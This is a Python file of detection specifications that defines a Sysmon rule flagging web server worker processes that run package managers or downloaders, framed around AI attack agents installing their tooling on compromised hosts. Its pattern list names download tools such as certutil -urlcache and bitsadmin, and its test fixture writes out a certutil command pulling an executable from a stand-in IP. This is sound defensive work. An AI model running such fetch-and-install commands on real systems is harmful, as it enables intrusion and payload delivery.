"""Agentic offensive frameworks: single-event rules for what agents do in place.

The sequences and tempo an AI attack agent shows are fusion's job
(`services/fusion/app/services/agentic_tempo.py` and `agentic_behaviours.py`).
What belongs in the corpus is the single event that is already a finding on
its own. The reports on agentic offensive frameworks describe agents that
install their offensive tooling at runtime, or write an equivalent script, on
whatever host they reach. On a web server that shows as the server's own
worker process running a package manager or a download.

Every spec carries the vendor envelope that proves it, as the second
authoring pass does (`detection_specs_part6_coverage.py`):
`scripts/check_scenario_family_alignment.py` sends it through the real
`windows_event` connector and the real engine and requires the rule to fire.
The envelope is a Sysmon record as Windows Event Forwarding exports it, with
`System` and `EventData` nested; the connector is what lifts them into the
namespace the rule reads.
"""

from __future__ import annotations

from typing import Any

from detection_specs_part3_helpers import FP_AUTOMATION, S  # type: ignore[import-not-found]

#: Web server worker processes, as Sysmon records `Image`/`ParentImage`.
_WEB_SERVER_PARENT = [
    r"\\w3wp\.exe$",
    r"\\httpd\.exe$",
    r"\\nginx\.exe$",
    r"\\php-cgi\.exe$",
    r"\\tomcat\d*\.exe$",
]

#: A package manager or downloader asked to fetch and install something.
_RUNTIME_TOOLING = [
    r"\bpip\d?(\.exe)?\s+install\b",
    r"-m\s+pip\s+install\b",
    r"\bgo(\.exe)?\s+install\b",
    r"\bnpm(\.cmd)?\s+(i|install)\s+(-g|--global)\b",
    r"\bchoco(\.exe)?\s+install\b",
    r"\bwinget(\.exe)?\s+install\b",
    r"\bcertutil(\.exe)?\s+.*-urlcache\b",
    r"\bbitsadmin(\.exe)?\s+/transfer\b",
    r"invoke-webrequest|\biwr\s+https?://|downloadstring\(|downloadfile\(",
    r"\bcurl(\.exe)?\s+.*\s(-o|--output)\s",
]


def sysmon_process(parent: str, image: str, command: str, host: str = "WEB-01") -> dict[str, Any]:
    """A Sysmon process-creation record (EventID 1), as WEF exports it."""
    return {
        "System": {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": host,
            "TimeCreated": "2026-11-01T10:00:00Z",
            "EventRecordID": 4242,
        },
        "EventData": {
            "UtcTime": "2026-11-01 10:00:00.000",
            "ProcessId": "4120",
            "Image": image,
            "CommandLine": command,
            "ParentImage": parent,
            "ParentCommandLine": parent,
            "User": "IIS APPPOOL\\DefaultAppPool",
        },
    }


def R(*, family: str, category: str, emitter: str, proof: dict[str, Any], **kwargs: Any) -> dict[str, Any]:
    spec = S(**kwargs)
    spec["family"] = family
    spec["_category"] = category
    spec["proof"] = (emitter, proof)
    return spec


AGENTIC_RULES: list[dict] = [
    R(
        family="agentic-offensive-frameworks",
        category="endpoint",
        emitter="windows_event",
        proof=sysmon_process(
            "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
            "C:\\Windows\\System32\\certutil.exe",
            "certutil.exe -urlcache -split -f http://203.0.113.50/t.exe C:\\Windows\\Temp\\t.exe",
        ),
        slug="win-web-server-installs-tooling",
        name="Web Server Process Installs Tooling At Runtime",
        severity="high",
        mitre=["t1105", "t1505.003"],
        product="windows",
        service="sysmon",
        when={
            "ParentImage_pattern_match_any": _WEB_SERVER_PARENT,
            "CommandLine_pattern_match_any": _RUNTIME_TOOLING,
        },
        fp=[
            FP_AUTOMATION,
            "A web application that legitimately shells out to a package manager on deploy (allowlist the application pool)",
        ],
        playbook="tpl-webshell",
        description=(
            "A web server's own worker process ran a package manager or a downloader. Agentic offensive frameworks "
            "install their tooling at runtime on the hosts they reach, and on a web server that is the server process "
            "fetching code. A deployment pipeline does this from its own agent, not from the application pool."
        ),
        positive={
            "ParentImage": "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
            "Image": "C:\\Python312\\python.exe",
            "CommandLine": "python.exe -m pip install impacket",
            "host": "WEB-01",
        },
        negative={
            "ParentImage": "C:\\Windows\\explorer.exe",
            "Image": "C:\\Python312\\python.exe",
            "CommandLine": "python.exe -m pip install impacket",
            "host": "DEV-07",
        },
    ),
]


def _by_category(rules: list[dict[str, Any]]) -> dict[str, list[dict[str, Any]]]:
    out: dict[str, list[dict[str, Any]]] = {}
    for spec in rules:
        out.setdefault(spec.pop("_category"), []).append(spec)
    return out


BY_CATEGORY = _by_category(AGENTIC_RULES)
AGENTIC_ENDPOINT: list[dict] = BY_CATEGORY.get("endpoint", [])
